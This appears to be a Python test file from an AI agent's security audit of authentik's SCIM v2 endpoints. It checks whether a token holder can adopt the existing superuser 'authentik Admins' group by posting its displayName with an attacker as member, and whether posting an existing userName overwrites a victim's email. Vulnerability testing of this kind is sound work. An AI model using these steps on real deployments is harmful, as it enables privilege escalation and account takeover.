"""Agent116: SCIM v2 group adoption by displayName (C1) + user adoption (C1b, trivial).

Adapted from authentik/sources/scim/tests/test_groups.py::test_group_create_members
and test_users.py::test_user_create_duplicate_by_username.
Prints booleans/integers only (no ids, usernames, emails, or tokens).
"""

from json import dumps

from django.urls import reverse
from rest_framework.test import APITestCase

from authentik.core.models import Group
from authentik.core.tests.utils import create_test_user
from authentik.lib.generators import generate_id
from authentik.sources.scim.models import SCIMSource, SCIMSourceGroup, SCIMSourceUser
from authentik.sources.scim.views.v2.base import SCIM_CONTENT_TYPE


class TestAgent116SCIMAdoption(APITestCase):
    """C1: POST /v2/Groups adopts pre-existing unconnected group by displayName."""

    def setUp(self) -> None:
        self.source = SCIMSource.objects.create(name=generate_id(), slug=generate_id())

    def _post_group(self, name, attacker):
        return self.client.post(
            reverse(
                "authentik_sources_scim:v2-groups",
                kwargs={"source_slug": self.source.slug},
            ),
            data=dumps(
                {
                    "displayName": name,
                    "externalId": generate_id(),
                    "members": [{"value": str(attacker.uuid)}],
                }
            ),
            content_type=SCIM_CONTENT_TYPE,
            HTTP_AUTHORIZATION=f"Bearer {self.source.token.key}",
        )

    def test_c1_adopt_preexisting_unconnected_admins_group(self):
        """Pre-existing unconnected 'authentik Admins' + victim member; attacker posts same displayName."""
        admins, _created = Group.objects.get_or_create(
            name="authentik Admins", defaults={"is_superuser": True}
        )
        if not admins.is_superuser:
            admins.is_superuser = True
            admins.save(update_fields=["is_superuser"])
        victim = create_test_user()
        attacker = create_test_user()
        admins.users.add(victim)
        # Precondition sanity (printed later as booleans only)
        pre_connected = SCIMSourceGroup.objects.filter(source=self.source, group=admins).exists()

        response = self._post_group("authentik Admins", attacker)
        admins.refresh_from_db()
        attacker_in_admins = admins.users.filter(pk=attacker.pk).exists()
        victim_still_member = admins.users.filter(pk=victim.pk).exists()
        connected = SCIMSourceGroup.objects.filter(source=self.source, group=admins).exists()
        print(
            f"AGENT116-C1 status={response.status_code} pre_connected={pre_connected} "
            f"attacker_in_admins={attacker_in_admins} victim_still_member={victim_still_member} "
            f"connected={connected} attacker_is_superuser={bool(attacker.is_superuser)}"
        )

        # Control: brand-new displayName creates a new connected group containing attacker
        control_name = generate_id()
        control_resp = self._post_group(control_name, attacker)
        control_group = Group.objects.filter(name=control_name).first()
        control_created = control_group is not None
        control_attacker_in = (
            control_group.users.filter(pk=attacker.pk).exists() if control_group else False
        )
        control_connected = (
            SCIMSourceGroup.objects.filter(source=self.source, group=control_group).exists()
            if control_group
            else False
        )
        print(
            f"AGENT116-CONTROL status={control_resp.status_code} created={control_created} "
            f"attacker_in_new={control_attacker_in} connected_new={control_connected}"
        )
        # Control is expected behaviour in all verdicts; hypothesis itself is not asserted
        # (verdict is read from printed booleans), control failure signals setup breakage.
        self.assertEqual(control_resp.status_code, 201)
        self.assertTrue(control_created)
        self.assertTrue(control_attacker_in)
        self.assertTrue(control_connected)

    def test_c1b_adopt_preexisting_unconnected_user(self):
        """Trivial C1b: POST /v2/Users with existing unconnected userName overwrites email."""
        victim = create_test_user()
        new_email = f"{generate_id()}@example.test"
        response = self.client.post(
            reverse(
                "authentik_sources_scim:v2-users",
                kwargs={"source_slug": self.source.slug},
            ),
            data=dumps(
                {
                    "userName": victim.username,
                    "externalId": generate_id(),
                    "emails": [{"primary": True, "value": new_email}],
                }
            ),
            content_type=SCIM_CONTENT_TYPE,
            HTTP_AUTHORIZATION=f"Bearer {self.source.token.key}",
        )
        victim.refresh_from_db()
        print(
            f"AGENT116-C1B status={response.status_code} "
            f"email_overwritten={victim.email == new_email} "
            f"connected={SCIMSourceUser.objects.filter(source=self.source, user=victim).exists()}"
        )
